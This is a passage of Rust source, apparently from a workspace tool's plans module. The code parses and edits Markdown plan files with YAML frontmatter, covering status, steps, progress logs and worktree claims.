//! Plans in `notes/plans/`: Markdown files with YAML frontmatter. workbay reads the
//! frontmatter to show plan status and to tell which plan owns which worktree, and reads
//! the body for open steps and the progress log.
//!
//! Edits are line-based, not a parse and re-serialize: plans are written by people and
//! agents, and their comments, ordering, and formatting must survive.

use std::fmt::Write as _;
use std::fs;
use std::path::Path;

use anyhow::{Context, Result, bail};
use serde::{Deserialize, Serialize};

use crate::workspace;

/// The plan template's file name; never listed as a plan.
pub const TEMPLATE_FILE: &str = "TEMPLATE.md";

/// Where plans live, relative to the workspace root.
pub const PLANS_DIR: &str = "notes/plans";

const LOG_HEADING: &str = "Progress log";
const STEPS_HEADING: &str = "Steps";
pub const OUTCOME_HEADING: &str = "Outcome";

#[derive(Clone, Debug)]
pub struct Plan {
    pub file_name: String,
    pub title: String,
    pub meta: Meta,
    /// Why the frontmatter couldn't be read, if it couldn't.
    pub problem: Option<String>,
    /// Unchecked items in the Steps section.
    pub open_steps: Vec<String>,
    /// Every checkbox in the Steps section, numbered from 1 the way `wb plan step` counts.
    pub steps: Vec<Step>,
    /// Entries in the Progress log section, oldest first.
    pub log: Vec<LogEntry>,
    /// List items in the Progress log section that aren't entries (a missing or wrong
    /// date, say), which would otherwise be skipped without a word.
    pub bad_log_lines: Vec<String>,
}

/// Plan frontmatter. Every field is optional so a half-written plan still loads.
#[derive(Clone, Debug, Default, Deserialize, Serialize)]
pub struct Meta {
    #[serde(default)]
    pub status: Option<String>,
    #[serde(default)]
    pub owner: Option<String>,
    #[serde(default)]
    pub waiting_on: Option<String>,
    #[serde(default)]
    pub created: Option<String>,
    #[serde(default)]
    pub updated: Option<String>,
    #[serde(default)]
    pub task: Option<String>,
    #[serde(default)]
    pub repos: Option<Vec<PlanRepo>>,
}

/// One entry in a plan's Progress log: `- YYYY-MM-DD (author): text`, where the author
/// is optional and indented lines below continue the text.
#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
pub struct LogEntry {
    pub date: String,
    pub author: Option<String>,
    pub text: String,
}

impl LogEntry {
    /// The entry as Markdown lines, each ending in a newline.
    fn render(&self) -> String {
        let mut lines = self.text.trim().lines();
        let first = lines.next().unwrap_or_default();
        let mut out = match &self.author {
            Some(author) => format!("- {} ({author}): {first}\n", self.date),
            None => format!("- {}: {first}\n", self.date),
        };
        for line in lines {
            if line.trim().is_empty() {
                continue;
            }
            out.push_str("  ");
            out.push_str(line.trim_end());
            out.push('\n');
        }
        out
    }
}

/// An author name that fits in a log entry: no parentheses or line breaks.
pub fn clean_author(author: &str) -> Option<String> {
    let cleaned: String = author
        .chars()
        .filter(|c| !matches!(c, '(' | ')') && !c.is_control())
        .collect();
    let cleaned = cleaned.trim();
    (!cleaned.is_empty()).then(|| cleaned.to_owned())
}

/// One entry in a plan's `repos:` block.
#[derive(Clone, Debug, Default, Deserialize, Serialize)]
pub struct PlanRepo {
    #[serde(default)]
    pub repo: Option<String>,
    #[serde(default)]
    pub branch: Option<String>,
    #[serde(default)]
    pub worktree: Option<String>,
    #[serde(default)]
    pub pr: Option<String>,
}

impl Plan {
    /// The plan's status, or "?" if it has none.
    pub fn status(&self) -> &str {
        self.meta
            .status
            .as_deref()
            .filter(|s| !s.is_empty())
            .unwrap_or("?")
    }

    /// Whether the plan is still in play (not done or abandoned).
    pub fn is_open(&self) -> bool {
        !matches!(self.status(), "done" | "abandoned")
    }

    /// Whether the plan's `repos:` block names this worktree path.
    pub fn names_worktree(&self, worktree: &str) -> bool {
        self.meta.repos.iter().flatten().any(|entry| {
            entry
                .worktree
                .as_deref()
                .is_some_and(|w| w.trim_end_matches('/') == worktree)
        })
    }

    /// Whether the plan's `repos:` block names this worktree: by path, or by branch in an
    /// entry for the same repo or for no repo (written by hand). Every command uses this
    /// one rule, so `wb status`, `wb brief`, and `wb clean` agree. An entry for another
    /// repo never matches by branch: several repos' worktrees can share a branch name.
    pub fn claims(&self, repo: &str, worktree: &str, branch: Option<&str>) -> bool {
        self.meta.repos.iter().flatten().any(|entry| {
            let path_matches = entry
                .worktree
                .as_deref()
                .is_some_and(|w| w.trim_end_matches('/') == worktree);
            let branch_matches = branch.is_some()
                && entry.branch.as_deref() == branch
                && entry.repo.as_deref().is_none_or(|r| r == repo);
            path_matches || branch_matches
        })
    }
}

/// Every plan in the workspace at `root`, sorted by file name (oldest first, given dated
/// names). A symlinked plan is listed with a problem, not read: workspace contents are
/// untrusted, and a link could point anywhere.
pub fn load_all(root: &Path) -> Result<Vec<Plan>> {
    workspace::reject_symlinks(root, Path::new(PLANS_DIR))?;
    let dir = root.join(PLANS_DIR);
    let mut plans = Vec::new();
    let Ok(entries) = fs::read_dir(&dir) else {
        return Ok(plans);
    };
    for entry in entries {
        let entry = entry?;
        let path = entry.path();
        let Some(file_name) = path.file_name().map(|n| n.to_string_lossy().into_owned()) else {
            continue;
        };
        if file_name == TEMPLATE_FILE
            || !path
                .extension()
                .is_some_and(|ext| ext.eq_ignore_ascii_case("md"))
        {
            continue;
        }
        let file_type = entry.file_type()?;
        if file_type.is_symlink() {
            plans.push(Plan {
                problem: Some("a symlink, which workbay doesn't follow".to_owned()),
                ..parse(file_name, "")
            });
            continue;
        }
        if !file_type.is_file() {
            continue;
        }
        let text = fs::read_to_string(&path)
            .with_context(|| format!("couldn't read {}", path.display()))?;
        plans.push(parse(file_name, &text));
    }
    plans.sort_by(|a, b| a.file_name.cmp(&b.file_name));
    Ok(plans)
}

/// The plan that `query` names: a file name, with or without `.md` or a leading
/// `notes/plans/`, the slug after the date (`fix-login`), or a unique part of the name.
pub fn resolve<'a>(plans: &'a [Plan], query: &str) -> Result<&'a Plan> {
    let query = query.trim();
    let query = query.strip_prefix("notes/plans/").unwrap_or(query);
    let stem_query = query.strip_suffix(".md").unwrap_or(query);
    if stem_query.is_empty() || stem_query.contains(['/', '\\']) {
        bail!("'{query}' isn't a plan name; use a file name from `wb plan ls`");
    }
    let stem = |plan: &Plan| plan.file_name.trim_end_matches(".md").to_owned();
    let exact: Vec<&Plan> = plans.iter().filter(|p| stem(p) == stem_query).collect();
    let slug: Vec<&Plan> = plans
        .iter()
        .filter(|p| stem(p).ends_with(&format!("-{stem_query}")))
        .collect();
    let partial: Vec<&Plan> = plans
        .iter()
        .filter(|p| stem(p).contains(stem_query))
        .collect();
    // The worktree or branch a plan claims: `fix-rounding` for a plan titled "Fix the
    // rounding bug" whose worktree is worktrees/app/fix-rounding.
    let claimed: Vec<&Plan> = plans
        .iter()
        .filter(|p| {
            p.meta.repos.iter().flatten().any(|entry| {
                let by_worktree = entry
                    .worktree
                    .as_deref()
                    .and_then(|w| w.trim_end_matches('/').rsplit('/').next())
                    .is_some_and(|name| name == stem_query);
                let by_branch = entry.branch.as_deref().is_some_and(|branch| {
                    branch == stem_query || branch.rsplit('/').next() == Some(stem_query)
                });
                by_worktree || by_branch
            })
        })
        .collect();
    // A done plan on a reused worktree or branch name isn't the one meant, when an open
    // one claims it too.
    let claimed = if claimed.iter().any(|p| p.is_open()) {
        claimed.into_iter().filter(|p| p.is_open()).collect()
    } else {
        claimed
    };
    for matches in [exact, slug, partial, claimed] {
        match matches.as_slice() {
            [] => {}
            [one] => return Ok(one),
            many => {
                let names: Vec<&str> = many.iter().map(|p| p.file_name.as_str()).collect();
                bail!(
                    "'{query}' matches {} plans ({}); use more of the file name",
                    many.len(),
                    names.join(", ")
                );
            }
        }
    }
    match closest(plans, stem_query) {
        Some(close) => {
            bail!(
                "no plan matches '{query}' in notes/plans/; did you mean `{close}`? (see `wb plan ls --all`)"
            )
        }
        None => bail!("no plan matches '{query}' in notes/plans/ (see `wb plan ls --all`)"),
    }
}

/// The plan name closest to a mistyped `query`, as the slug after the date: within a few
/// edits, scaled to the name's length.
fn closest(plans: &[Plan], query: &str) -> Option<String> {
    plans
        .iter()
        .map(|plan| {
            let stem = plan.file_name.trim_end_matches(".md");
            let slug = slug_after_date(stem);
            (crate::ui::distance(query, slug), slug.to_owned())
        })
        .filter(|(distance, slug)| *distance <= (slug.len() / 4).max(2))
        .min()
        .map(|(_, slug)| slug)
        .filter(|slug| is_plain_name(slug))
}

/// The part of a plan's file stem after its `YYYY-MM-DD-` date, or the whole stem.
pub fn slug_after_date(stem: &str) -> &str {
    let dated = stem.get(..10).is_some_and(is_date) && stem.get(10..11) == Some("-");
    if dated { &stem[11..] } else { stem }
}

/// Whether `query` names `plan` by its whole name or the slug after the date: not by
/// a part of it.
pub fn names(plan: &Plan, query: &str) -> bool {
    let stem = plan.file_name.trim_end_matches(".md");
    let query = query.trim().trim_end_matches(".md");
    stem == query || slug_after_date(stem) == query
}

/// Today's date as YYYY-MM-DD, in local time.
pub fn today() -> String {
    jiff::ZonedDateTime::now().date().to_string()
}

pub fn parse(file_name: String, text: &str) -> Plan {
    let (frontmatter, body) = split_frontmatter(text);
    let title = body
        .lines()
        .find_map(|line| line.strip_prefix("# "))
        .unwrap_or_default()
        .trim()
        .to_owned();
    let (meta, problem) = match frontmatter {
        None => (Meta::default(), Some("no YAML frontmatter".to_owned())),
        Some(yaml) => match serde_saphyr::from_str::<Option<Meta>>(yaml) {
            Ok(meta) => (meta.unwrap_or_default(), None),
            Err(err) => (
                Meta::default(),
                Some(format!("invalid YAML frontmatter: {err}")),
            ),
        },
    };
    Plan {
        file_name,
        title,
        meta,
        problem,
        open_steps: open_steps(body),
        steps: steps(body),
        log: log_entries(body),
        bad_log_lines: bad_log_lines(body),
    }
}

/// Letters, digits, `-`, `_`, and `.`, starting with a letter or digit: a plan name that's
/// safe to put in a shell command unquoted. Plan names are untrusted (a workspace can be
/// someone else's repo), so suggested commands only include plain ones.
pub fn is_plain_name(name: &str) -> bool {
    name.starts_with(|c: char| c.is_ascii_alphanumeric())
        && name
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
}

/// The plan's name for commands like `wb plan note <name>`: its file stem when that's
/// plain, else a `<plan>` placeholder.
/// The plan's name without its date, for commit messages: `fix-login`.
pub fn short_name(plan: &Plan) -> &str {
    slug_after_date(command_name(plan))
}

pub fn command_name(plan: &Plan) -> &str {
    let stem = plan.file_name.trim_end_matches(".md");
    if is_plain_name(stem) { stem } else { "<plan>" }
}

/// The command that commits one workspace file and nothing else, from anywhere in the
/// workspace: `area` is the commit message prefix (`plan`, `notes`), as AGENTS.md lists.
pub fn commit_command(path: &str, area: &str, what: &str) -> String {
    // The path can be a plan's file name: workspace content, so quoted.
    let path = crate::shell::word(path);
    let message = crate::shell::word(&format!("{area}: {what}"));
    format!(
        "git -C \"$(wb root)\" add -- {path} && git -C \"$(wb root)\" commit -m {message} -- {path}"
    )
}

/// The workspace's plan scaffold, or the built-in one. Never fails: a missing or
/// unreadable scaffold means the built-in one.
pub fn template_text(root: &Path) -> String {
    let relative = format!("{PLANS_DIR}/{TEMPLATE_FILE}");
    workspace::reject_symlinks(root, Path::new(&relative))
        .ok()
        .and_then(|()| fs::read_to_string(root.join(&relative)).ok())
        .unwrap_or_else(|| FALLBACK_TEMPLATE.to_owned())
}

/// The sections of a plan that still hold the scaffold's text word for word: `## `
/// sections with content in the template, except the ones filled in later (the
/// progress log and the outcome).
pub fn placeholder_sections(text: &str, template: &str) -> Vec<String> {
    let content = |text: &str, heading: &str| {
        section(text, heading).map(|lines| lines.join("\n").trim().to_owned())
    };
    template
        .lines()
        .filter_map(|line| line.strip_prefix("## ").map(str::trim))
        .filter(|heading| {
            !heading.eq_ignore_ascii_case(LOG_HEADING)
                && !heading.eq_ignore_ascii_case(OUTCOME_HEADING)
        })
        .filter(|heading| {
            let scaffold = content(template, heading).unwrap_or_default();
            !scaffold.is_empty() && content(text, heading).as_deref() == Some(scaffold.as_str())
        })
        .map(str::to_owned)
        .collect()
}

/// The lines of the `## heading` section (not including the heading), matched
/// case-insensitively. Ends at the next `#` or `##` heading.
pub fn section<'a>(text: &'a str, heading: &str) -> Option<Vec<&'a str>> {
    let lines: Vec<&str> = text.lines().collect();
    let start = lines.iter().position(|line| is_heading(line, heading))?;
    let end = lines[start + 1..]
        .iter()
        .position(|line| is_section_break(line))
        .map_or(lines.len(), |offset| start + 1 + offset);
    Some(lines[start + 1..end].to_vec())
}

fn is_heading(line: &str, heading: &str) -> bool {
    line.strip_prefix("## ")
        .is_some_and(|rest| rest.trim().eq_ignore_ascii_case(heading))
}

fn is_section_break(line: &str) -> bool {
    line.starts_with("## ") || line.starts_with("# ")
}

/// One checkbox in a plan's Steps section.
#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
pub struct Step {
    pub number: usize,
    pub done: bool,
    pub text: String,
}

/// A checkbox line's state and text: `- [ ] text` or `- [x] text`.
fn checkbox(line: &str) -> Option<(bool, &str)> {
    let item = line.trim_start();
    if let Some(rest) = item.strip_prefix("- [ ]") {
        Some((false, rest.trim()))
    } else {
        item.strip_prefix("- [x]")
            .or_else(|| item.strip_prefix("- [X]"))
            .map(|rest| (true, rest.trim()))
    }
}

fn steps(body: &str) -> Vec<Step> {
    section(body, STEPS_HEADING)
        .unwrap_or_default()
        .iter()
        .filter_map(|line| checkbox(line))
        .enumerate()
        .map(|(i, (done, text))| Step {
            number: i + 1,
            done,
            text: text.to_owned(),
        })
        .collect()
}

fn open_steps(body: &str) -> Vec<String> {
    section(body, STEPS_HEADING)
        .unwrap_or_default()
        .iter()
        .filter_map(|line| line.trim_start().strip_prefix("- [ ]"))
        .map(|step| step.trim().to_owned())
        .filter(|step| !step.is_empty())
        .collect()
}

fn bad_log_lines(body: &str) -> Vec<String> {
    section(body, LOG_HEADING)
        .unwrap_or_default()
        .iter()
        .filter(|line| line.starts_with("- ") || line.starts_with("* "))
        .filter(|line| parse_entry(line).is_none())
        .map(|line| line.trim_end().to_owned())
        .collect()
}

fn log_entries(body: &str) -> Vec<LogEntry> {
    let mut entries: Vec<LogEntry> = Vec::new();
    let mut in_entry = false;
    for line in section(body, LOG_HEADING).unwrap_or_default() {
        if let Some(entry) = parse_entry(line) {
            entries.push(entry);
            in_entry = true;
        } else if in_entry
            && line.starts_with([' ', '\t'])
            && !line.trim().is_empty()
            && let Some(entry) = entries.last_mut()
        {
            entry.text.push('\n');
            entry.text.push_str(line.trim());
        } else {
            in_entry = false;
        }
    }
    entries
}

fn parse_entry(line: &str) -> Option<LogEntry> {
    let rest = line.strip_prefix("- ")?;
    let date = rest.get(..10)?;
    if !is_date(date) {
        return None;
    }
    let rest = &rest[10..];
    let (author, text) = if let Some(rest) = rest.strip_prefix(" (") {
        let (author, text) = rest.split_once("):")?;
        (clean_author(author), text)
    } else {
        (None, rest.strip_prefix(':')?)
    };
    Some(LogEntry {
        date: date.to_owned(),
        author,
        text: text.trim().to_owned(),
    })
}

/// A real YYYY-MM-DD date (not 2026-02-31).
pub fn is_date(text: &str) -> bool {
    let bytes = text.as_bytes();
    bytes.len() == 10
        && bytes.iter().enumerate().all(|(i, b)| match i {
            4 | 7 => *b == b'-',
            _ => b.is_ascii_digit(),
        })
        && text.parse::<jiff::civil::Date>().is_ok()
}

/// Appends `entry` to the end of the Progress log section, creating the section at the
/// end of the plan if there isn't one.
pub fn append_log(text: &str, entry: &LogEntry) -> String {
    let rendered = entry.render();
    let lines: Vec<&str> = text.split_inclusive('\n').collect();
    let (frontmatter_lines, _) = frontmatter_bounds(&lines).unwrap_or((0, 0));
    let heading = lines
        .iter()
        .enumerate()
        .skip(frontmatter_lines)
        .find(|(_, line)| is_heading(line.trim_end(), LOG_HEADING))
        .map(|(i, _)| i);
    let Some(heading) = heading else {
        let mut out = text.to_owned();
        if !out.is_empty() && !out.ends_with('\n') {
            out.push('\n');
        }
        let _ = write!(out, "\n## {LOG_HEADING}\n\n{rendered}");
        return out;
    };
    let end = lines[heading + 1..]
        .iter()
        .position(|line| is_section_break(line))
        .map_or(lines.len(), |offset| heading + 1 + offset);
    let last = (heading + 1..end)
        .rev()
        .find(|&i| !lines[i].trim().is_empty())
        .unwrap_or(heading);
    let mut insert = String::new();
    let last_is_entry =
        last > heading && (lines[last].starts_with("- ") || lines[last].starts_with([' ', '\t']));
    if !last_is_entry {
        insert.push('\n');
    }
    insert.push_str(&rendered);
    if end < lines.len() && last + 1 == end {
        insert.push('\n');
    }
    let mut out = String::new();
    for (i, line) in lines.iter().enumerate() {
        out.push_str(line);
        if i == last {
            if !line.ends_with('\n') {
                out.push('\n');
            }
            out.push_str(&insert);
        }
    }
    out
}

/// The line indexes of the frontmatter: (index after the closing `---`, index of the
/// closing `---`). `None` without frontmatter.
fn frontmatter_bounds(lines: &[&str]) -> Option<(usize, usize)> {
    if lines.first().map(|line| line.trim_end()) != Some("---") {
        return None;
    }
    let close = lines
        .iter()
        .skip(1)
        .position(|line| line.trim_end() == "---")
        .map(|offset| offset + 1)?;
    Some((close + 1, close))
}

/// Whether `text` starts with YAML frontmatter.
pub fn has_frontmatter(text: &str) -> bool {
    let lines: Vec<&str> = text.split_inclusive('\n').collect();
    frontmatter_bounds(&lines).is_some()
}

/// Whether the frontmatter has a top-level `key:` line.
pub fn has_field(text: &str, key: &str) -> bool {
    let lines: Vec<&str> = text.split_inclusive('\n').collect();
    let Some((_, close)) = frontmatter_bounds(&lines) else {
        return false;
    };
    let prefix = format!("{key}:");
    lines[1..close].iter().any(|line| line.starts_with(&prefix))
}

/// Sets a top-level frontmatter field to `value`, keeping a trailing comment. Adds the
/// field at the end of the frontmatter if it isn't there.
pub fn set_field(text: &str, key: &str, value: &str) -> Result<String> {
    let lines: Vec<&str> = text.split_inclusive('\n').collect();
    let Some((_, close)) = frontmatter_bounds(&lines) else {
        bail!("the plan has no YAML frontmatter (a block between `---` lines at the top)");
    };
    let prefix = format!("{key}:");
    let mut out = String::new();
    let mut found = false;
    for (i, line) in lines.iter().enumerate() {
        if !found && i > 0 && i < close && line.starts_with(&prefix) {
            out.push_str(&replace_value(line, key, value));
            found = true;
        } else {
            if i == close && !found {
                out.push_str(&field_line(key, value));
                out.push('\n');
                found = true;
            }
            out.push_str(line);
        }
    }
    Ok(out)
}

fn field_line(key: &str, value: &str) -> String {
    let value = yaml_scalar(value);
    if value.is_empty() {
        format!("{key}:")
    } else {
        format!("{key}: {value}")
    }
}

/// `line` (a `key: value  # comment` line, possibly indented or a list item) with a new
/// value. The comment keeps its column where it fits.
fn replace_value(line: &str, key: &str, value: &str) -> String {
    let newline = if line.ends_with("\r\n") {
        "\r\n"
    } else if line.ends_with('\n') {
        "\n"
    } else {
        ""
    };
    let content = line.trim_end_matches(['\n', '\r']);
    let key_at = content.find(&format!("{key}:")).unwrap_or(0);
    let lead = &content[..key_at];
    let after_key = &content[key_at + key.len() + 1..];
    let comment = after_key
        .char_indices()
        .find(|&(i, c)| c == '#' && (i == 0 || after_key[..i].ends_with([' ', '\t'])))
        .map(|(i, _)| (key_at + key.len() + 1 + i, &after_key[i..]));
    let mut out = format!("{lead}{}", field_line(key, value));
    if let Some((column, comment)) = comment {
        let pad = column.saturating_sub(out.chars().count()).max(1);
        out.push_str(&" ".repeat(pad));
        out.push_str(comment);
    }
    out.push_str(newline);
    out
}

/// `value` as a YAML scalar: plain when that's unambiguous, otherwise double-quoted.
fn yaml_scalar(value: &str) -> String {
    let plain = !value.is_empty()
        && value
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "-_./:@+".contains(c))
        && value.starts_with(|c: char| c.is_ascii_alphanumeric())
        && !value.contains(": ")
        && !matches!(
            value.to_ascii_lowercase().as_str(),
            "true" | "false" | "yes" | "no" | "on" | "off" | "null" | "y" | "n"
        )
        && value.parse::<f64>().is_err();
    if value.is_empty() || plain {
        value.to_owned()
    } else {
        serde_json::to_string(value).unwrap_or_else(|_| format!("{value:?}"))
    }
}

/// Records a worktree in the plan's `repos:` block. Fills in the template's placeholder
/// entry (`repo: <repo>`) if there is one, otherwise appends an entry. Returns `None` if
/// the plan already names this worktree.
pub fn add_repo(text: &str, repo: &str, branch: &str, worktree: &str) -> Result<Option<String>> {
    let current = parse("plan.md".to_owned(), text);
    if let Some(problem) = current.problem {
        bail!("can't edit the plan's frontmatter: {problem}");
    }
    // By path only: several repos' worktrees can share a branch name.
    if current.names_worktree(worktree) {
        return Ok(None);
    }
    let lines: Vec<&str> = text.split_inclusive('\n').collect();
    let (_, close) = frontmatter_bounds(&lines).context("the plan has no YAML frontmatter")?;
    let repos_at = (1..close).find(|&i| lines[i].starts_with("repos:"));
    let mut out: Vec<String> = lines.iter().map(|line| (*line).to_owned()).collect();
    let entry = |indent: &str| {
        vec![
            format!("{indent}- {}\n", field_line("repo", repo)),
            format!("{indent}  {}\n", field_line("branch", branch)),
            format!("{indent}  {}\n", field_line("worktree", worktree)),
            format!("{indent}  pr:\n"),
        ]
    };
    match repos_at {
        None => {
            let mut block = vec!["repos:\n".to_owned()];
            block.extend(entry("  "));
            out.splice(close..close, block);
        }
        Some(at) => {
            let block_end = (at + 1..close)
                .find(|&i| !lines[i].starts_with([' ', '\t', '-']))
                .unwrap_or(close);
            let inline = lines[at]["repos:".len()..].trim();
            let inline_value = if inline.starts_with('#') {
                ""
            } else {
                inline.split(" #").next().unwrap_or_default().trim()
            };
            match inline_value {
                "" => {}
                "[]" => out[at] = replace_value(lines[at], "repos", ""),
                _ => bail!(
                    "the plan's `repos:` isn't a block list, so it can't be edited automatically"
                ),
            }
            if let Some((start, end)) = placeholder(&lines[at + 1..block_end]) {
                for line in &mut out[at + 1 + start..at + 1 + end] {
                    for (key, value) in [("repo", repo), ("branch", branch), ("worktree", worktree)]
                    {
                        if is_item_key(line, key) {
                            *line = replace_value(line, key, value);
                        }
                    }
                }
            } else {
                let indent = lines[at + 1..block_end]
                    .iter()
                    .find_map(|line| {
                        let trimmed = line.trim_start();
                        trimmed
                            .starts_with('-')
                            .then(|| line[..line.len() - trimmed.len()].to_owned())
                    })
                    .unwrap_or_else(|| "  ".to_owned());
                out.splice(block_end..block_end, entry(&indent));
            }
        }
    }
    let updated = out.concat();
    let check = parse("plan.md".to_owned(), &updated);
    if check.problem.is_some() || !check.names_worktree(worktree) {
        bail!("couldn't record the worktree in the plan's `repos:` block automatically");
    }
    Ok(Some(updated))
}

/// Checks off (or with `done = false`, unchecks) one item of the Steps section, chosen by
/// its number (counting every checkbox, from 1) or by text that only it contains (case
/// ignored). Returns the new text and the step's text.
pub fn set_step(text: &str, selector: &str, done: bool) -> Result<(String, String)> {
    let lines: Vec<&str> = text.split_inclusive('\n').collect();
    let (body_start, _) = frontmatter_bounds(&lines).unwrap_or((0, 0));
    let Some(heading) =
        (body_start..lines.len()).find(|&i| is_heading(lines[i].trim_end(), STEPS_HEADING))
    else {
        bail!("the plan has no `## {STEPS_HEADING}` section");
    };
    let end = (heading + 1..lines.len())
        .find(|&i| is_section_break(lines[i]))
        .unwrap_or(lines.len());
    let items: Vec<(usize, bool, String)> = (heading + 1..end)
        .filter_map(|i| checkbox(lines[i]).map(|(checked, step)| (i, checked, step.to_owned())))
        .collect();
    let state = |checked: bool| {
        if checked {
            "checked off"
        } else {
            "not checked off"
        }
    };
    let chosen = if let Ok(number) = selector.trim().parse::<usize>() {
        match number.checked_sub(1).and_then(|index| items.get(index)) {
            Some((_, checked, step)) if *checked == done => {
                bail!("step {number} (\"{step}\") is already {}", state(done))
            }
            Some((index, _, step)) => (*index, step.clone()),
            None => bail!(
                "the plan has {} steps; pick one by number (1 to {}, as `wb plan show` numbers them) or by its text",
                items.len(),
                items.len()
            ),
        }
    } else {
        // Among the steps this would change first, so a word in one open step works even
        // when a done step has it too.
        let needle = selector.trim().to_lowercase();
        let matches = |want: bool| -> Vec<&(usize, bool, String)> {
            items
                .iter()
                .filter(|(_, checked, step)| {
                    *checked == want && step.to_lowercase().contains(&needle)
                })
                .collect()
        };
        match matches(!done).as_slice() {
            [(index, _, step)] => (*index, step.clone()),
            [] => match matches(done).as_slice() {
                [] => bail!("no step contains '{selector}' (see `wb plan show`)"),
                [(_, _, step), ..] => bail!("\"{step}\" is already {}", state(done)),
            },
            many => bail!(
                "'{selector}' matches {} steps; use more of the text, or the step's number",
                many.len()
            ),
        }
    };
    let (index, step) = chosen;
    let line = lines[index];
    let at = line.find("- [").expect("steps start with a checkbox");
    let mark = if done { "x" } else { " " };
    let updated = format!("{}- [{mark}]{}", &line[..at], &line[at + 5..]);
    let mut out = String::new();
    for (i, original) in lines.iter().enumerate() {
        out.push_str(if i == index { &updated } else { original });
    }
    Ok((out, step))
}

/// The worktree an edit is for: its repo, its path in the workspace, and its branch.
pub struct Here<'a> {
    pub repo: &'a str,
    pub worktree: &'a str,
    pub branch: Option<&'a str>,
}

/// Sets `key` in one entry of the `repos:` block: the one for the worktree `here` (matched
/// as `Plan::claims` matches, by path or by branch), else the plan's only entry. Adds the
/// key to the entry if it isn't there.
pub fn set_repo_field(
    text: &str,
    here: Option<&Here<'_>>,
    key: &str,
    value: &str,
) -> Result<String> {
    let current = parse("plan.md".to_owned(), text);
    if let Some(problem) = current.problem {
        bail!("can't edit the plan's frontmatter: {problem}");
    }
    let entries = current.meta.repos.unwrap_or_default();
    let by_path = here.and_then(|here| {
        entries.iter().position(|entry| {
            entry
                .worktree
                .as_deref()
                .is_some_and(|w| w.trim_end_matches('/') == here.worktree)
        })
    });
    let by_branch = here.and_then(|here| {
        entries.iter().position(|entry| {
            here.branch.is_some()
                && entry.branch.as_deref() == here.branch
                && entry.repo.as_deref().is_none_or(|r| r == here.repo)
        })
    });
    let index = by_path
        .or(by_branch)
        .or_else(|| (entries.len() == 1).then_some(0));
    let Some(index) = index else {
        bail!(
            "the plan has {} worktree entries; run it inside the worktree this is for",
            entries.len()
        );
    };
    let lines: Vec<&str> = text.split_inclusive('\n').collect();
    let (_, close) = frontmatter_bounds(&lines).context("the plan has no YAML frontmatter")?;
    let repos_at = (1..close)
        .find(|&i| lines[i].starts_with("repos:"))
        .context("the plan has no `repos:` block")?;
    let block_end = (repos_at + 1..close)
        .find(|&i| !lines[i].starts_with([' ', '\t', '-']))
        .unwrap_or(close);
    let starts: Vec<usize> = entry_starts(&lines[repos_at + 1..block_end])
        .into_iter()
        .map(|i| repos_at + 1 + i)
        .collect();
    let (Some(&start), entry_end) = (
        starts.get(index),
        starts.get(index + 1).copied().unwrap_or(block_end),
    ) else {
        bail!("couldn't find the worktree's entry in the `repos:` block");
    };
    let mut out: Vec<String> = lines.iter().map(|line| (*line).to_owned()).collect();
    if let Some(at) = (start..entry_end).find(|&i| is_item_key(lines[i], key)) {
        out[at] = replace_value(lines[at], key, value);
    } else {
        let dash = lines[start].len() - lines[start].trim_start().len();
        let indent = " ".repeat(dash + 2);
        out.insert(entry_end, format!("{indent}{}\n", field_line(key, value)));
    }
    let updated = out.concat();
    let check = parse("plan.md".to_owned(), &updated);
    if check.problem.is_some() {
        bail!("couldn't set `{key}` in the plan's `repos:` block automatically");
    }
    Ok(updated)
}

/// The lines of a `repos:` block where its entries start: list items at the first
/// item's indentation. A list nested inside an entry is indented further and doesn't
/// count.
fn entry_starts(block: &[&str]) -> Vec<usize> {
    let indent = |line: &str| line.len() - line.trim_start().len();
    let Some(column) = block
        .iter()
        .find(|line| line.trim_start().starts_with('-'))
        .map(|line| indent(line))
    else {
        return Vec::new();
    };
    block
        .iter()
        .enumerate()
        .filter(|(_, line)| line.trim_start().starts_with('-') && indent(line) == column)
        .map(|(i, _)| i)
        .collect()
}

fn is_item_key(line: &str, key: &str) -> bool {
    let trimmed = line.trim_start();
    let trimmed = trimmed.strip_prefix("- ").unwrap_or(trimmed).trim_start();
    trimmed.starts_with(&format!("{key}:"))
}

/// The line range, within a `repos:` block, of an entry whose `repo:` is a `<...>`
/// placeholder.
fn placeholder(block: &[&str]) -> Option<(usize, usize)> {
    let starts = entry_starts(block);
    for (n, &start) in starts.iter().enumerate() {
        let end = starts.get(n + 1).copied().unwrap_or(block.len());
        let is_placeholder = block[start..end].iter().any(|line| {
            is_item_key(line, "repo")
                && line
                    .split_once("repo:")
                    .is_some_and(|(_, value)| value.trim_start().starts_with('<'))
        });
        if is_placeholder {
            return Some((start, end));
        }
    }
    None
}

/// The YAML between the `---` lines at the top of `text`, if it has any.
pub fn frontmatter(text: &str) -> Option<&str> {
    split_frontmatter(text).0
}

fn split_frontmatter(text: &str) -> (Option<&str>, &str) {
    let Some(rest) = text
        .strip_prefix("---\n")
        .or_else(|| text.strip_prefix("---\r\n"))
    else {
        return (None, text);
    };
    let mut offset = 0;
    for line in rest.split_inclusive('\n') {
        if line.trim_end() == "---" {
            return (Some(&rest[..offset]), &rest[offset + line.len()..]);
        }
        offset += line.len();
    }
    (None, text)
}

/// The plan that claims a worktree, as "file (status)". Prefers open plans.
pub fn owner(plans: &[Plan], repo: &str, worktree: &str, branch: Option<&str>) -> Option<String> {
    claiming_plan(plans, repo, worktree, branch)
        .map(|best| format!("{} ({})", best.file_name, best.status()))
}

/// The plan that claims a worktree (see `Plan::claims`): the first open one, else the
/// first one.
pub fn claiming_plan<'a>(
    plans: &'a [Plan],
    repo: &str,
    worktree: &str,
    branch: Option<&str>,
) -> Option<&'a Plan> {
    let mut claimants = plans
        .iter()
        .filter(|plan| plan.claims(repo, worktree, branch));
    let first = claimants.next()?;
    if first.is_open() {
        return Some(first);
    }
    Some(claimants.find(|plan| plan.is_open()).unwrap_or(first))
}

/// A file-name-safe slug: lowercase letters, digits, and single dashes.
pub fn slugify(title: &str) -> String {
    let mut slug = String::new();
    for c in title.chars() {
        // "banker's" is one word: `bankers`, not `banker-s`.
        if matches!(c, '\'' | '\u{2019}') {
            continue;
        }
        if c.is_ascii_alphanumeric() {
            slug.push(c.to_ascii_lowercase());
        } else if !slug.ends_with('-') && !slug.is_empty() {
            slug.push('-');
        }
    }
    let mut slug = slug.trim_end_matches('-').to_owned();
    if slug.len() > 60 {
